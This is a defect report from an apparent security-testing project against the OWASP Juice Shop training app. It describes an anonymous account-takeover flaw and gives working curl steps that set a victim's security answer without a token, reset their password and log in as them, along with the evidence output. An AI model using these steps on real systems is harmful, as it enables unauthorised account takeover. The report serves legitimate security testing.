# JS-025 A guest can set the security answer of any account that has none, then reset its password

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-05                                                                                                                      |
| OWASP       | A07:2025 Authentication Failures · API2:2023 Broken Authentication                                                         |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/auth.spec.ts` (`DEFECTS.securityAnswerTakeover`)                                             |

## Preconditions

An account without a security answer. Registration is two requests (`POST /api/Users`, then
`POST /api/SecurityAnswers`), and the first one alone creates a working account: `repro-env.sh` registers customers
A and B that way, so neither has an answer.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
# A guest, with no token, gives B a security answer of their choice ...
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -X POST "$BASE/api/SecurityAnswers" -H 'Content-Type: application/json' \
  -d "{\"UserId\":$ID_B,\"answer\":\"chosen-by-a-guest\",\"SecurityQuestionId\":1}"
# ... resets B's password with it ...
NEW_PASSWORD='Sg-takeover!Bb7y'
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -X POST "$BASE/rest/user/reset-password" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL_B\",\"answer\":\"chosen-by-a-guest\",\"new\":\"$NEW_PASSWORD\",\"repeat\":\"$NEW_PASSWORD\"}"
# ... and signs in as B.
login "$EMAIL_B" "$NEW_PASSWORD" | jget authentication.umail
# An answer that exists cannot be replaced: only accounts without one are exposed.
curl -s -w '\nHTTP %{http_code}\n' -X POST "$BASE/api/SecurityAnswers" -H 'Content-Type: application/json' \
  -d "{\"UserId\":$ID_B,\"answer\":\"again\",\"SecurityQuestionId\":1}"
```

## Expected

The first request is refused with HTTP 401 or 403: an answer can only be set by the account itself, during its own
registration. The reset then fails and B keeps their password.

## Actual

HTTP 201 for the guest's answer and HTTP 200 for the reset; the new password signs in as B. A second answer for the
same account is refused (HTTP 400, "UserId must be unique").

## Evidence

```text
HTTP 201
HTTP 200
sg+repro-1796663225-b@shopguard.test
{"message":"Validation error","errors":[{"field":"UserId","message":"UserId must be unique"}]}
HTTP 400
```

## Impact

Full account takeover by an anonymous visitor, in two requests, for every account without a security answer: accounts
created through the API, and any registration whose second step failed or has not happened yet. User ids are
sequential, so a script can try them all. Accounts registered through the web form already have an answer and are
safe from this path.
